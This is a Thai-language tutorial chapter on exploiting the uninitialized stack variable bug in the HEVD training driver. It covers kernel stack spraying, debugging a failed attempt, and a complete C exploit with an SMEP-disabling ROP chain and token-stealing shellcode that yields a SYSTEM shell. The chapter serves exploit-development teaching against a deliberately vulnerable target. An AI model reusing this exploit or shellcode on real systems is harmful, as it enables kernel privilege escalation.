---
title: "HEVD: Uninitialized Stack Variable"
order: 50
draft: true
description: ตัวแปรที่ไม่ได้กำหนดค่าเริ่มต้น จะมีค่าเป็นอะไร ? คำตอบคือ "ของที่คนก่อนหน้าทิ้งไว้" แล้วถ้าคนก่อนหน้าคือเราล่ะ ?
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-uninitialized-stack-variable/cover.png
downloads:
  - name: win-hevd-uninitialized-stack.zip
    url: /downloads/pwnbook/windows/win-hevd-uninitialized-stack.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ในภาษา C ถ้าเราประกาศตัวแปรไว้เฉย ๆ โดยไม่ใส่ค่าเริ่มต้น

```c
int x;
printf("%d\n", x);      // ได้อะไร ?
```

`x` ไม่ได้เป็น `0` นะครับ การประกาศตัวแปรบน stack คือแค่การ **จองที่** (`sub rsp, ...`) ไม่มีใครมาล้างให้ ค่าของ `x` เลยเป็น **อะไรก็ตามที่ค้างอยู่ตรงนั้น** จาก function ก่อนหน้าที่เคยใช้ stack ช่วงเดียวกัน

เพราะฉะนั้นแล้ว ถ้าตัวแปรนั้นเป็น function pointer และ **คนที่ใช้ stack ตรงนั้นก่อนหน้าคือเรา** ล่ะ ?

บทนี้จะต่างจากบทอื่นนิดนึงครับ เพราะรอบแรกผม **ทำไม่สำเร็จ** 555 แต่การไล่หาว่าทำไมมันไม่สำเร็จ สอนเรื่อง stack ของ `Kernel` ได้เยอะกว่าตอนที่สำเร็จอีก เลยขอเล่าทั้งหมดเลย

> [!IMPORTANT]
> บทนี้ใช้ `Stack Pivot` จากบท [Type Confusion](/pwnbook/windows/kernel-stack-based/hevd-type-confusion/) และ `read64()` จากบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) ครับ

----
# ช่องโหว่

source อยู่ในไฟล์ [UninitializedMemoryStack.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/UninitializedMemoryStack.c)

```c title="UninitializedMemoryStack.h / UninitializedMemoryStack.c (ตัดมาบางส่วน)" {4,13,17-20,22-25}
typedef struct _UNINITIALIZED_MEMORY_STACK
{
    ULONG Value;
    FunctionPointer Callback;
    ULONG Buffer[58];
} UNINITIALIZED_MEMORY_STACK;

NTSTATUS TriggerUninitializedMemoryStack(_In_ PVOID UserBuffer)
{
    ULONG UserValue = 0;
    ULONG MagicValue = 0xBAD0B0B0;

    UNINITIALIZED_MEMORY_STACK UninitializedMemory;         // [1] ไม่มี = { 0 }
    ...
    UserValue = *(PULONG)UserBuffer;

    if (UserValue == MagicValue) {                          // [2]
        UninitializedMemory.Value = UserValue;
        UninitializedMemory.Callback = &UninitializedMemoryStackObjectCallback;
    }

    if (UninitializedMemory.Callback)                       // [3]
    {
        UninitializedMemory.Callback();
    }
}
```

- `[1]` ประกาศ struct ไว้บน stack เฉย ๆ (version ที่ปลอดภัยเขียนว่า `= { 0 }`)
- `[2]` ถ้าเราส่งค่า `0xBAD0B0B0` มา มันถึงจะตั้ง `Callback` ให้
- `[3]` แต่ไม่ว่าจะตั้งหรือไม่ตั้ง มันก็เรียก `Callback` อยู่ดี (ถ้าไม่ใช่ `NULL`)

เพราะฉะนั้นแล้ว ถ้าเราส่งค่าอื่นที่ไม่ใช่ magic `Callback` ก็คือของที่ค้างอยู่บน stack ครับ

| | ค่า |
|:---|:---|
| `IOCTL` code | `0x22202F` |
| `Callback` อยู่ที่ | `rsp+0x28` ของ `TriggerUninitializedMemoryStack` |
| `Return Address` หลัง `call` | `HEVD + 0x87844` |

```asm title="WinDbg : uf HEVD!TriggerUninitializedMemoryStack (ตัดมาบางส่วน)" {3-5}
    mov     eax,0BAD0B0B0h
    cmp     ebx,eax
    jne     HEVD!TriggerUninitializedMemoryStack+0x8c       ; ไม่ใช่ magic -> ข้ามการตั้งค่า
    ...
    mov     rax,qword ptr [rsp+28h]                         ; Callback
    test    rax,rax
    je      HEVD!TriggerUninitializedMemoryStack+0xd8
    call    rax
```

สถานการณ์เหมือนบท `Type Confusion` เลยครับ **ได้ `call` 1 ครั้ง ไม่ได้คุม stack** ถ้าเราทำให้ช่อง `rsp+0x28` เป็น address ของ gadget pivot ได้ ที่เหลือก็ยกของเดิมมาทั้งชุด

# Stack Spray

> 🤔 "แล้วเราจะไปเขียนอะไรลง stack ของ Kernel ได้ยังไง ?"

ทุกครั้งที่เราเรียก `syscall` `Kernel` จะทำงานบน **Kernel stack ของ thread เรา** ครับ และ เป็น stack ก้อนเดิมทุกครั้ง `syscall` ตัวหนึ่งทำงานเสร็จก็ถอย `rsp` กลับขึ้นไป แต่ **ข้อมูลที่มันเขียนไว้ไม่ได้ถูกล้าง** `syscall` ตัวถัดไปของ thread เดียวกันก็มาใช้ที่เดิมต่อ

เพราะฉะนั้นแล้วเราต้องการ `syscall` สักตัวที่ **เอาข้อมูลของเราไปวางบน stack เยอะ ๆ** และ ตัวที่นิยมใช้กันคือ `NtMapUserPhysicalPages` ครับ

```asm title="WinDbg : u nt!NtMapUserPhysicalPages (ตัดมาบางส่วน)" {1,3,5-6,8,10}
    sub     rsp,1070h                                   ; [1] frame ใหญ่มาก
    ...
    mov     r15d,200h
    ...
    cmp     rdx,r15                                     ; [2] จำนวนช่อง > 0x200 ?
    ja      nt!NtMapUserPhysicalPages+0x11f             ;     ถ้าใช่ ไปขอ Pool แทน
    lea     rdi,[rsp+60h]                               ; [3] buffer บน stack
    ...
    call    nt!MiCaptureUlongPtrArray                   ; [4] copy array ของเราลงไป
    ...
    call    nt!MiGetAweNode                             ; [5] ค่อยมาเช็คว่า address ถูกไหม
```

function นี้รับ array ของตัวเลข 8 bytes จากเรา ถ้ามีไม่เกิน `0x200` (512) ช่อง มันจะ copy ทั้งหมดลง buffer บน stack **ก่อน** แล้วค่อยเช็คว่า argument อื่นถูกต้องไหม เราส่ง address มั่ว ๆ ไปมันก็ return error กลับมาครับ แต่ข้อมูล 4,096 bytes ของเราถูกทิ้งไว้บน stack เรียบร้อยแล้ว

> [!WARNING]
> writeup เก่า ๆ จะบอกว่าใส่ได้ 1,024 ช่อง แต่บน build ที่ผมใช้ (`20348`) มันเหลือ `0x200` ช่องครับ ถ้าใส่เกิน มันจะไปขอ `Pool` แทน แล้วบน stack ก็ไม่มีของเราเลยสักช่อง ผมเสียจอฟ้าไป 1 รอบกว่าจะรู้ 😭

```flow title="แผนของเรา"
syscall 1 | `NtMapUserPhysicalPages(NULL, 512, spray)` | ทิ้ง address ของ gadget pivot ไว้ 512 ช่อง
! syscall 2 | `DeviceIoControl(0x22202F)` | `UninitializedMemory` ถูกจองทับลงบนของที่เราทิ้งไว้
* HEVD | `call [rsp+0x28]` | gadget pivot
+ stack ปลอม | `ROP` ปิด `SMEP` แล้วเข้า shellcode | ของเดิมจากบท Type Confusion
```

# รอบแรก: จอฟ้า

![bsod](/images/pwnbook/windows/kernel-stack-based/hevd-uninitialized-stack-variable/bsod.jpg "ไม่เป็นไปตามแผน")

จอฟ้าครับ 😭 แถมเครื่องผม reboot ไปก่อนจะเขียน dump เสร็จด้วย เลยเปิด dump ดูไม่ได้ว่ามัน `call` ไปที่ไหน

> 🤔 "แล้วจะรู้ได้ยังไงว่าบน stack มีอะไร ?"

เรามี `read64()` อยู่ครับ และ มันอ่าน stack ของ `Kernel` ได้ด้วย ผมเลยเขียนโปรแกรมเล็ก ๆ ชื่อ `peek.c` (อยู่ในไฟล์ zip) ให้มัน spray เหมือนเดิมแต่ใช้ค่า `0x4242424242424242` แล้วใช้ `read64()` อ่าน stack ช่วงนั้นกลับมาดู

ตำแหน่งบน stack ผมจะอ้างจากช่อง `X` (ช่องที่เก็บ `Return Address` ของ handler) แบบเดียวกับบท [Stack Buffer Overflow (GS)](/pwnbook/windows/kernel-data-only/hevd-stack-buffer-overflow-gs/) นะครับ เพราะ handler ทุกตัวของ `HEVD` ถูกเรียกจากช่องเดียวกัน

```stack title="Callback อยู่ตรงไหนเมื่อเทียบกับ X"
X | กลับไป IrpDeviceIoCtlHandler | `Return Address` ของ handler
X-0x28 | frame ของ IoctlHandler | `sub rsp, 0x28`
X-0x30 | กลับไป IoctlHandler | `Return Address` ของ `Trigger`
X-0x38 | saved r14 | `push r14`
...
! X-0x140 | UninitializedMemory.Callback | `rsp+0x28`
X-0x148 | UninitializedMemory.Value | `rsp+0x20`
X-0x168 | (shadow space) | `rsp` หลัง `sub rsp, 0x130`
```

ช่องที่เราต้องการคือ **`X-0x140`** แล้วนี่คือสิ่งที่ `peek.exe` อ่านกลับมาได้

```text title="peek.exe" {5} "****** H" "EVD_IOCT" "L_ARBITR" "ARY_WRIT"
X-0x158  ffffec8479000a38  8..y....
X-0x150  fffff8015c51eeee  ..Q\....
X-0x148  0000000000000000  ........
X-0x140  0000000000000080  ........
X-0x138  0000000000000000  ........
X-0x130  fffff8015c51eedc  ..Q\....
X-0x128  48202a2a2a2a2a2a  ****** H
X-0x120  54434f495f445645  EVD_IOCT
X-0x118  5254494252415f4c  L_ARBITR
X-0x110  544952575f595241  ARY_WRIT
X-0x108  2a2a2a2a00000000  ....****
X-0x100  000000000000001f  ........
```

ไม่มี `0x4242424242424242` ของเราเลยครับ แต่มี **ข้อความ** อยู่บน stack แทน `****** HEVD_IOCTL_ARBITRARY_WRIT...`

มันคือข้อความที่ `HEVD` พิมพ์ออก debugger ครับ

```c title="HackSysExtremeVulnerableDriver.c (ตัดมาบางส่วน)" {2}
case HEVD_IOCTL_UNINITIALIZED_MEMORY_STACK:
    DbgPrint("****** HEVD_IOCTL_UNINITIALIZED_MEMORY_STACK ******\n");
    Status = UninitializedMemoryStackIoctlHandler(Irp, IrpSp);
    DbgPrint("****** HEVD_IOCTL_UNINITIALIZED_MEMORY_STACK ******\n");
    break;
```

ก่อนจะเรียก handler ทุกตัว `IrpDeviceIoCtlHandler` จะ `DbgPrint` ชื่อ `IOCTL` ก่อน 1 บรรทัด และ `DbgPrint` ต้องประกอบข้อความใน buffer บน stack ของมันเอง ซึ่ง **อยู่ลึกลงไปจาก `X` พอดีกับที่ `UninitializedMemory` กำลังจะมาอยู่**

```memory
id: stack-reuse
title: ใครใช้ stack ช่วงนี้บ้าง
caption: เริ่มจาก stack ที่ยังไม่มีอะไร (ช่อง `X-0x140` คือที่ที่ `Callback` จะมาอยู่)
[Kernel stack ของ thread เรา]
X       | (ว่าง)
X-0x128 | (ว่าง)
X-0x140 | (ว่าง) | ช่องเป้าหมาย
X-0x148 | (ว่าง)
--- `syscall` 1 : `NtMapUserPhysicalPages` copy array ของเราลงมาเต็มช่วงนี้
X .. X-0x148 = gadget pivot #green
--- `syscall` 2 : `DeviceIoControl` เข้ามาถึง `IrpDeviceIoCtlHandler` ซึ่งจะ `call` handler จากช่อง `X`
X = (frame ของ IrpDeviceIoCtlHandler) #none
--- แต่ก่อนจะ `call` handler มัน `DbgPrint` ชื่อ `IOCTL` ก่อน ตัวแปรของ `DbgPrint` เขียนทับของเราไปหมด
X-0x128 = "****** HEVD_IOCTL_..." | buffer ของ DbgPrint #red
X-0x140 = 0x80 | ตัวแปรของ DbgPrint #red
X-0x148 = 0 #red
--- `DbgPrint` return แล้ว `Trigger` ถึงค่อยจอง `UninitializedMemory` ลงมาที่เดิม ได้ `Callback` = `0x80`
X = กลับไป IrpDeviceIoCtlHandler | Return Address ของ handler
X-0x140 | UninitializedMemory.Callback #red
X-0x148 | UninitializedMemory.Value #dim
```

เพราะฉะนั้นแล้ว `Callback` ของเราเป็น **`0x80`** ทุกครั้งครับ (ผมลอง reboot แล้วรันใหม่ ได้ค่าเดิม) `Kernel` เลย `call 0x80` ซึ่งเป็น address ที่ไม่มีอะไรอยู่ แล้วก็จอฟ้า

> [!NOTE]
> `peek.exe` อ่าน stack ผ่าน `IOCTL` ของ Arbitrary Write ข้อความที่เห็นเลยเป็น `..._ARBITRARY_WRITE` ไม่ใช่ `..._UNINITIALIZED_MEMORY_STACK` ครับ แต่ `DbgPrint` ทั้ง 2 บรรทัดถูกเรียกจาก function เดียวกัน (`IrpDeviceIoCtlHandler`) ที่ความลึกเดียวกัน ตัวแปรของมันเลยลงที่ช่องเดียวกัน

> 🤔 "งั้นก็ map memory ไว้ที่ address `0x80` แล้ววาง shellcode ไว้สิ ?"

สมัย Windows 7 ทำได้ครับ (ท่านี้ชื่อ `NULL Page Mapping`) แต่ตั้งแต่ Windows 8 เป็นต้นมา Windows **ไม่ให้ Process ทั่วไปจอง memory ใน 64 KB แรก** แล้ว บัค `NULL Pointer Dereference` ของ `HEVD` ก็ตายไปด้วยเหตุผลเดียวกัน

## สรุปว่าบัคนี้ใช้ไม่ได้ ?

บนเครื่องของผม **ตามค่าเริ่มต้น ใช้ไม่ได้ครับ** ของที่ค้างอยู่ในตัวแปรมาจาก `DbgPrint` ของ `HEVD` เอง ไม่ใช่จาก `syscall` ก่อนหน้า และ เราคุมค่านั้นไม่ได้

นี่คือบทเรียนที่สำคัญที่สุดของบัคประเภทนี้เลยครับ

> ตัวแปรที่ไม่ได้ initialize จะมีค่าเป็นของ **คนล่าสุด** ที่ใช้ stack ตรงนั้น ซึ่งไม่จำเป็นต้องเป็นเรา

# ปิด DbgPrint แล้วลองใหม่

`Driver` ของจริงที่ปล่อยให้คนใช้ ไม่มี `DbgPrint` ทุกบรรทัดแบบ `HEVD` หรอกครับ เพราะฉะนั้นแล้วเพื่อให้เห็นว่าท่า `Stack Spray` มันทำงานยังไง ผมจะ **ปิดการพิมพ์ของ `HEVD`** ดู

Windows มีตัวกรองว่าข้อความ debug ของ component ไหนจะถูกพิมพ์บ้าง ของ `Driver` ทั่วไปอยู่ในตัวแปร `nt!Kd_IHVDRIVER_Mask` บนเครื่องผมมันมีค่า `0xf` (พิมพ์ทุกระดับ) ถ้าตั้งเป็น `0` `DbgPrint` จะ return ตั้งแต่ต้น function โดยที่ยังไม่ได้ประกอบข้อความเลย

```text title="WinDbg (kd -kl)"
lkd> dd nt!Kd_IHVDRIVER_Mask L1
fffff805`4cb279fc  0000000f
lkd> ed nt!Kd_IHVDRIVER_Mask 0
```

> [!CAUTION] นี่คือการปรับ Lab ไม่ใช่ส่วนหนึ่งของ exploit
> คำสั่งด้านบนต้องใช้ `Kernel` debugger ซึ่งคนโจมตีจริงไม่มีครับ ผมทำเพื่อจำลองสถานการณ์ "ถ้า `Driver` ตัวนี้ไม่ได้ `DbgPrint`" เท่านั้น และ ค่านี้จะกลับเป็นค่าเดิมเองหลัง reboot

# Exploit

```c title="exploit.c" collapse={23-44} {17,91-97,99-101}
// exploit.c : HEVD Uninitialized Stack Variable + Stack Pivot (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_UNINITIALIZED_STACK 0x22202F

#define PIVOT         0x2ccaf0          // mov esp, 0x440f41c1 ; ret
#define FAKE_STACK    0x440f41c1
#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8
#define CR4_ORIGINAL  0x3506f8
#define HEVD_RETURN   0x87844           // HEVD!TriggerUninitializedMemoryStack+0xd8
#define SPRAY_COUNT   512               // NtMapUserPhysicalPages เก็บบน stack ได้มากสุด 512 ช่อง

typedef unsigned long long u64;

typedef LONG (NTAPI *NtMapUserPhysicalPages_t)(PVOID VirtualAddress, ULONG_PTR NumberOfPages, PULONG_PTR UserPfnArray);

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x89, 0xc2,                                       // mov rdx, rax
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x48, 0x8b, 0x52, 0x28,                                 // mov rdx, [rdx+0x28]      ; --- หา stack เดิม ---
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <Return Address ใน HEVD>
    0x48, 0x83, 0xea, 0x08,                                 // sub rdx, 8
    0x48, 0x39, 0x0a,                                       // cmp [rdx], rcx
    0x75, 0xf7,                                             // jne -> ไล่ลงไปเรื่อย ๆ
    0x48, 0x89, 0xd4,                                       // mov rsp, rdx             ; กลับมาใช้ stack ของ Kernel
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

u64 driver_base(const char *name) {
    LPVOID drivers[1024];
    DWORD  needed;
    char   base_name[260];
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    for (DWORD i = 0; i < needed / sizeof(LPVOID); i++) {
        GetDeviceDriverBaseNameA(drivers[i], base_name, sizeof(base_name));
        if (!_stricmp(base_name, name)) return (u64)drivers[i];
    }
    return 0;
}

int main(int argc, char **argv) {
    DWORD ret;

    u64 nt   = driver_base("ntoskrnl.exe");
    u64 hevd = driver_base("HEVD.sys");
    printf("[+] nt base    = %llx\n", nt);
    printf("[+] HEVD base  = %llx\n", hevd);

    // [1] shellcode
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(u64 *)(shellcode + 0x44) = hevd + HEVD_RETURN;
    *(u64 *)(shellcode + 0x5a) = CR4_ORIGINAL;
    *(u64 *)(shellcode + 0x64) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));

    // [2] stack ปลอม ตรง address ที่ gadget บังคับไว้
    char *page = VirtualAlloc((LPVOID)0x440f0000, 0x10000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) { puts("[-] cannot map fake stack"); return 1; }
    memset(page, 0, 0x10000);
    VirtualLock(page, 0x10000);                             // ห้ามโดน page out
    printf("[+] fake stack = %x\n", FAKE_STACK);

    u64 *rop = (u64 *)FAKE_STACK;
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (u64)sc;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    // [3] ของที่จะทิ้งไว้บน Kernel stack : address ของ gadget pivot 512 ช่อง
    NtMapUserPhysicalPages_t NtMapUserPhysicalPages =
        (NtMapUserPhysicalPages_t)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtMapUserPhysicalPages");
    static u64 spray[SPRAY_COUNT];
    for (int i = 0; i < SPRAY_COUNT; i++) spray[i] = nt + PIVOT;

    u64 not_magic = 0x1337;                                 // อะไรก็ได้ที่ไม่ใช่ 0xBAD0B0B0

    // [4] spray แล้วเรียก HEVD ทันที ห้ามมี syscall อื่นคั่น
    NtMapUserPhysicalPages(NULL, SPRAY_COUNT, spray);
    DeviceIoControl(h, IOCTL_UNINITIALIZED_STACK, &not_magic, sizeof(not_magic), NULL, 0, &ret, NULL);

    puts("[+] back in user mode");
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

- `[3]` เตรียม array 512 ช่อง ทุกช่องคือ address ของ gadget `mov esp, 0x440f41c1 ; ret`
- `[4]` spray แล้วเรียก `HEVD` **ต่อกันทันที** ถ้ามี `syscall` อื่นมาคั่น (แม้แต่ `printf`) มันจะเขียนทับของที่เราทิ้งไว้

shellcode เหมือนบท `Type Confusion` ทุก byte ครับ เปลี่ยนแค่ `Return Address` ที่มันไล่หา เป็น `HEVD + 0x87844`

![system](/images/pwnbook/windows/kernel-stack-based/hevd-uninitialized-stack-variable/us-system.png "ปิด DbgPrint แล้ว ของที่ค้างอยู่ก็คือของเรา")

`nt authority\system` ครับ ^^ ผมรันไป 6 รอบ ได้ทุกรอบ แล้วพอตั้ง `Kd_IHVDRIVER_Mask` กลับเป็น `0xf` exploit ตัวเดิมก็จอฟ้าเหมือนรูปด้านบน

# สรุป

| | Type Confusion | Uninitialized Stack Variable |
|:---|:---|:---|
| function pointer มาจาก | ค่าที่เราส่งไปตรง ๆ | ของที่ค้างอยู่บน stack |
| วิธีวางค่า | ใส่ใน struct | `Stack Spray` ด้วย `syscall` ก่อนหน้า |
| ต้องระวัง | - | function อื่นที่ใช้ stack ช่วงเดียวกันก่อนถึงจุดที่มีบัค |
| หลังจากนั้น | `Stack Pivot` | `Stack Pivot` (ชุดเดิม) |

- ตัวแปรบน stack ที่ไม่ได้ initialize มีค่าเป็นของที่ function ก่อนหน้าทิ้งไว้
- `syscall` ของ thread เดียวกันใช้ `Kernel` stack ก้อนเดียวกัน เราเลย "ทิ้งของ" ไว้ให้ `syscall` ถัดไปได้
- แต่ระหว่างทางก่อนถึงบัค ถ้ามี function ไหนลงไปลึกถึงช่องนั้น ของเราก็หาย บน `HEVD` ตัวที่ทำลายคือ `DbgPrint` ของมันเอง
- ถ้าสงสัยว่าบน stack มีอะไร และ เรามี Arbitrary Read อยู่ **อ่านดูเลยครับ** อย่าเดา

ไฟล์ทั้งหมดอยู่ใน `win-hevd-uninitialized-stack.zip` ด้านบนนะครับ
